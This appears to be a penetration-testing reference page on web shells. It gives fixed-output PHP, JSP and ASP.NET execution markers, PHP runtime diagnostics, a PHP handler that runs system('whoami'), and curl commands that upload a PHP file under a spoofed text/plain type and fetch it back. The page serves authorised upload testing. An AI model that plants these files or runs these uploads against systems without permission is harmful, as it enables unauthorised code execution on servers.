---
title: Web Shells
description: >-
  Server-side execution markers, interpreter boundaries and short diagnostic handlers for uploaded scripts.
icon: user-secret
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Web Shells

{% hint style="info" %}
**What are Web Shells?**

A web shell is server-side code that exposes an execution interface through HTTP. Uploaded source only executes if the server routes it to an interpreter and the process has the required permissions; a successful upload or readable file is not enough.
{% endhint %}

PHP examples require a PHP execution path. Diagnostic handlers below use fixed commands or static markers; URL, file-extension and web-server routing behavior should be checked separately.

<details open>

<summary>Execution Markers</summary>

{% code title="Return a fixed PHP interpreter marker" overflow="wrap" %}
```php
<?php header('Content-Type: text/plain'); echo 'php-marker-01'; ?>
```
{% endcode %}

{% code title="Return a fixed JSP execution marker" overflow="wrap" %}
```jsp
<%@ page contentType="text/plain" %><% out.print("jsp-marker-01"); %>
```
{% endcode %}

{% code title="Return a fixed ASP.NET execution marker" overflow="wrap" %}
```aspx
<%@ Page Language="C#" %><% Response.ContentType = "text/plain"; Response.Write("aspx-marker-01"); %>
```
{% endcode %}

{% code title="Inspect the uploaded marker response" overflow="wrap" %}
```bash
curl -i https://app.example/uploads/marker.php
```
{% endcode %}

</details>

<details open>

<summary>PHP Runtime Diagnostics</summary>

{% code title="Identify the PHP worker's effective UID when POSIX is available" overflow="wrap" %}
```php
<?php header('Content-Type: text/plain'); echo function_exists('posix_geteuid') ? posix_geteuid() : 'POSIX unavailable'; ?>
```
{% endcode %}

{% code title="Inspect disabled command-execution functions" overflow="wrap" %}
```php
<?php header('Content-Type: text/plain'); echo ini_get('disable_functions'); ?>
```
{% endcode %}

{% code title="Inspect PHP version and execution interface" overflow="wrap" %}
```php
<?php header('Content-Type: text/plain'); echo PHP_VERSION . "\n" . PHP_SAPI; ?>
```
{% endcode %}

{% code title="Run a fixed identity command when system is enabled" overflow="wrap" %}
```php
<?php header('Content-Type: text/plain'); system('whoami'); ?>
```
{% endcode %}

</details>

<details open>

<summary>Upload & Routing</summary>

{% code title="Upload a marker using the endpoint's form field" overflow="wrap" %}
```bash
curl -i -F 'file=@marker.php;type=text/plain' https://app.example/upload
```
{% endcode %}

{% code title="Retrieve the marker without assuming the upload path" overflow="wrap" %}
```bash
curl -i https://app.example/files/FILE_ID
```
{% endcode %}

{% code title="Inspect response headers for source delivery or execution" overflow="wrap" %}
```bash
curl -sS -D headers.txt https://app.example/uploads/marker.php -o response.txt
cat headers.txt
cat response.txt
```
{% endcode %}

</details>
